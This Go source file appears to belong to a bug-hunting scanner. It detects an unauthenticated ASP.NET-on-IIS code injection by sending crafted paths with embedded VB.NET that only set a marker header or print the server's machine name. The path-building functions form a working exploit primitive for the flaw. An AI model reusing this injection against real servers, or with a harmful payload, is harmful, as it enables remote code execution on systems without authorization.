package main

// NemesIIS (CVE-2026-142748) detection: a code injection in the ASP.NET
// (.NET Framework) dynamic compilation pipeline, reached without a login
// through a crafted request path on IIS.
//
// The check follows iisniper (github.com/ynsmroztas/iisniper, MIT):
//
//  1. Header-marker request (iisniper's default mode): the injected VB.NET
//     sets the response header X-Marker to a random 12-letter marker and
//     ends the response. Only that exact header value counts.
//  2. Body-marker requests (iisniper --body, the "dinosn" path), one per
//     known WinSxS web-admin directory: the injected code writes
//     "NEMESIIS-RCE:" and the server's MachineName to the response. The
//     marker is written in two pieces, so a server that echoes the request
//     path never shows it.
//
// The injected code only sets a header or writes text and ends the
// response: nothing is written to the target and no command is run.
//
// Requests go through netx (scope exclusions, rate limit, -ua, -H, -proxy,
// resolve overrides). The path is sent byte for byte: url.URL.Opaque and
// RawQuery keep Go from cleaning "/..." segments or the backslashes.

import (
	"context"
	"crypto/rand"
	"errors"
	"fmt"
	"io"
	"math/big"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"

	"github.com/noureldinSAF/AutoHunting/netx"
)

// nemMarker is what the body-marker payload writes when it runs.
const nemMarker = "NEMESIIS-RCE:"

// nemMarkerHeader is the header the header-marker payload sets.
const nemMarkerHeader = "X-Marker"

// nemUQ is U+201D RIGHT DOUBLE QUOTATION MARK, which VB.NET accepts as a
// string delimiter.
const nemUQ = "”"

// nemLS is U+2028 LINE SEPARATOR, which VB.NET treats as a line break.
const nemLS = " "

// nemMaxErrors failed requests end the check of a host: it is not
// answering, and it is checked again later.
const nemMaxErrors = 3

// nemWinSxS is the list of known WinSxS directory names for ASP.NET web
// administration components (iisniper's list and its winsxs.txt). The
// body-marker requests try them in order and stop at the first hit.
var nemWinSxS = []string{
	// x86 / .NET 4.x
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
	"x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
	// amd64 / .NET 4.x
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
	"amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
	// Windows 10 / Server 2016+
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_59161a44c108e994",
	"amd64_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_4f2e7db4d0385808",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.19041.1_none_a0c3511bd585129a",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_10.0.14393.0_none_96dbb48be4b4810e",
	"x86_netfx-aspnet_webadmin_b03f5f7f11d50a3a_6.3.9600.16384_none_fae7ec4908907629",
}

// nemHeaderPayload is iisniper's vb_check: it sets X-Marker to marker.
func nemHeaderPayload(marker string) string {
	q, s := nemUQ, nemLS
	return q + `,1)` + s +
		`#If P=0` + s +
		`End Sub` + s +
		`Shared Sub New` + s +
		`Dim r=HttpContext.Current.Response` + s +
		`r.Headers(` + q + nemMarkerHeader + q + `)=` + q + marker + q + s +
		`r.End` + s +
		`End Sub` + s +
		`Sub R(__ctrl)` + s +
		`#Const P=1` + s +
		`#EndIf` + s +
		`'`
}

// nemHeaderPath is iisniper's build_path (depth 14, token /(X(A))/):
//
//	/(X(A))/:<payload>'/Windows/WinSxS/<dir>/default.aspx/<40 s>/..?\../..(x14)?x
func nemHeaderPath(marker, winsxsDir string) string {
	back := strings.TrimSuffix(strings.Repeat("../", 14), "/")
	return "/(X(A))/:" + nemPercentEncode(nemHeaderPayload(marker), "") + "'" +
		"/Windows/WinSxS/" + winsxsDir + "/default.aspx" +
		"/" + strings.Repeat("s", 40) + "/..?\\" + back + "?x"
}

// nemBuildPayload is iisniper's vb_body: it writes "NEMESIIS-RCE:" (in two
// pieces) and the MachineName. The nonce after the closing comment quote
// makes every URL unique.
func nemBuildPayload(nonce string) string {
	q, s := nemUQ, nemLS
	return q + `,1)` + s +
		`#If P=0` + s +
		`End Sub` + s +
		`Shared Sub New` + s +
		`Dim r=HttpContext.Current.Response` + s +
		`r.Write(` + q + `NEMESIIS-R` + q + `)` + s +
		`r.Write(` + q + `CE:` + q + `)` + s +
		`r.Write(System.Environment.MachineName)` + s +
		`r.Flush` + s +
		`r.End` + s +
		`End Sub` + s +
		`Sub R(__ctrl)` + s +
		`#Const P=1` + s +
		`#EndIf` + s +
		`'` + nonce
}

// nemBuildPath is iisniper's build_path_dinosn for one WinSxS directory:
//
//	/(X(A))/<payload>/.../...(x4)/Windows/WinSxS/<dir>/default.aspx/<42 s>/..?\..(x14)?x
func nemBuildPath(winsxsDir, nonce string) string {
	return "/(X(A))/" + nemPercentEncode(nemBuildPayload(nonce), ":,)=('") +
		strings.Repeat("/.../...", 4) +
		"/Windows/WinSxS/" + winsxsDir + "/default.aspx" +
		"/" + strings.Repeat("s", 42) + "/..?" +
		strings.Repeat(`\..`, 14) + "?x"
}

// nemPercentEncode matches Python's urllib.parse.quote(s, safe=safe):
// letters, digits, "_.-~" and the safe characters stay; every other byte
// (multi-byte UTF-8 included) is percent-encoded.
func nemPercentEncode(s, safe string) string {
	var b strings.Builder
	for _, r := range s {
		if r >= 'A' && r <= 'Z' || r >= 'a' && r <= 'z' || r >= '0' && r <= '9' ||
			r == '_' || r == '.' || r == '-' || r == '~' || r < 0x80 && strings.ContainsRune(safe, r) {
			b.WriteRune(r)
			continue
		}
		for _, c := range []byte(string(r)) {
			fmt.Fprintf(&b, "%%%02X", c)
		}
	}
	return b.String()
}

// nemRandLetters returns n random ASCII letters.
func nemRandLetters(n int) string {
	const letters = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ"
	b := make([]byte, n)
	for i := range b {
		k, err := rand.Int(rand.Reader, big.NewInt(int64(len(letters))))
		if err != nil {
			k = big.NewInt(int64(time.Now().UnixNano() % int64(len(letters))))
		}
		b[i] = letters[k.Int64()]
	}
	return string(b)
}

// nemRequest builds the GET for rawPath ("/path?query") on base so that the
// request line carries rawPath byte for byte. Through an HTTP proxy, a
// plain-http target needs the absolute URI on the request line; https goes
// through a CONNECT tunnel and SOCKS proxies take the origin form.
func nemRequest(ctx context.Context, base *url.URL, rawPath string) (*http.Request, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, base.Scheme+"://"+base.Host+"/", nil)
	if err != nil {
		return nil, err
	}
	path, query, hasQuery := strings.Cut(rawPath, "?")
	if p := netx.Settings().Proxy; p != nil && base.Scheme == "http" && (p.Scheme == "http" || p.Scheme == "https") {
		path = "//" + base.Host + path // RequestURI makes it http://host/path
	}
	req.URL.Path, req.URL.RawPath, req.URL.Opaque = "", "", path
	req.URL.RawQuery, req.URL.ForceQuery = query, hasQuery && query == ""
	req.Header.Set("Accept", "*/*")
	return req, nil
}

// nemGet sends one probe request and returns the status, headers and the
// first 64 KiB of the body.
func nemGet(ctx context.Context, client *http.Client, base *url.URL, rawPath string) (int, http.Header, string, error) {
	req, err := nemRequest(ctx, base, rawPath)
	if err != nil {
		return 0, nil, "", err
	}
	resp, err := client.Do(req)
	if err != nil {
		return 0, nil, "", err
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 64<<10))
	return resp.StatusCode, resp.Header, string(body), err
}

// nemCheckResult is the outcome for one service.
type nemCheckResult struct {
	URL      string
	Vuln     bool
	Host     string // MachineName the body-marker payload wrote
	Evidence string
	// Complete is false when a request failed or the stage stopped before
	// every request was answered: the host is checked again later.
	Complete bool
}

// line formats a confirmed result for iis_nemesiis.txt (URL first: the
// report takes the first field as the target).
func (r nemCheckResult) line() string {
	s := r.URL + "  CVE-2026-142748 confirmed  evidence: " + r.Evidence
	if r.Host != "" {
		s += "  [hostname:" + r.Host + "]"
	}
	return s
}

// nemProbeOne checks one service: the header-marker request, then one
// body-marker request per WinSxS directory, until one confirms.
func nemProbeOne(ctx context.Context, client *http.Client, baseURL string) nemCheckResult {
	res := nemCheckResult{URL: baseURL}
	base, err := url.Parse(baseURL)
	if err != nil || base.Host == "" || (base.Scheme != "http" && base.Scheme != "https") {
		res.Complete = true
		return res
	}
	errs := 0
	send := func(rawPath string) (http.Header, string, bool) {
		if errs >= nemMaxErrors || ctx.Err() != nil {
			errs = nemMaxErrors
			return nil, "", false
		}
		_, hdr, body, err := nemGet(ctx, client, base, rawPath)
		if err != nil {
			errs++
			if ctx.Err() != nil || errors.Is(err, netx.ErrExcluded) {
				errs = nemMaxErrors
			}
			if hdr == nil {
				return nil, "", false
			}
		}
		return hdr, body, true
	}

	marker := nemRandLetters(12)
	if hdr, _, ok := send(nemHeaderPath(marker, nemWinSxS[0])); ok && hdr.Get(nemMarkerHeader) == marker {
		res.Vuln, res.Complete = true, true
		res.Evidence = "the injected code set " + nemMarkerHeader + ": " + marker
		return res
	}
	nonce := nemRandLetters(8)
	for _, dir := range nemWinSxS {
		if errs >= nemMaxErrors {
			return res
		}
		_, body, ok := send(nemBuildPath(dir, nonce))
		if !ok {
			continue
		}
		if i := strings.Index(body, nemMarker); i >= 0 {
			res.Vuln, res.Complete = true, true
			res.Host = nemHostname(body[i+len(nemMarker):])
			res.Evidence = "the injected code wrote " + nemMarker + res.Host + " (WinSxS " + dir + ")"
			return res
		}
	}
	res.Complete = errs == 0
	return res
}

// nemHostname keeps the MachineName the payload wrote: up to 64 name
// characters.
func nemHostname(s string) string {
	end := 0
	for end < len(s) && end < 64 {
		c := s[end]
		if !(c >= 'A' && c <= 'Z' || c >= 'a' && c <= 'z' || c >= '0' && c <= '9' || c == '-' || c == '_' || c == '.') {
			break
		}
		end++
	}
	return s[:end]
}

// nemIsIIS reports whether a service may run ASP.NET on IIS: its Server
// header or detected technologies say so, or it hides its Server header.
func nemIsIIS(r probeResult) bool {
	for _, t := range r.Tech {
		if t == "IIS" || t == "ASP.NET" {
			return true
		}
	}
	srv := strings.ToLower(r.Server)
	if srv == "" {
		return true
	}
	return strings.Contains(srv, "iis") ||
		strings.Contains(srv, "microsoft") ||
		strings.Contains(srv, "asp")
}

// checkNemesIIS checks every given service (the caller picks them with
// nemIsIIS), up to min(concurrency, 20) at a time. The result has one entry
// per service, in order; services not reached before ctx ended are
// incomplete.
func checkNemesIIS(ctx context.Context, probes []probeResult, concurrency int, timeout time.Duration) []nemCheckResult {
	if timeout <= 0 {
		timeout = 15 * time.Second
	}
	tr := netx.Transport()
	tr.DisableKeepAlives = true
	client := &http.Client{Timeout: timeout, Transport: netx.Wrap(tr), CheckRedirect: netx.NoRedirect}

	results := make([]nemCheckResult, len(probes))
	for i, pr := range probes {
		results[i].URL = pr.URL
	}
	sem := make(chan struct{}, min(max(concurrency, 1), 20))
	var wg sync.WaitGroup
loop:
	for i, pr := range probes {
		select {
		case <-ctx.Done():
			break loop
		case sem <- struct{}{}:
		}
		wg.Add(1)
		go func() {
			defer wg.Done()
			defer func() { <-sem }()
			results[i] = nemProbeOne(ctx, client, pr.URL)
		}()
	}
	wg.Wait()
	return results
}
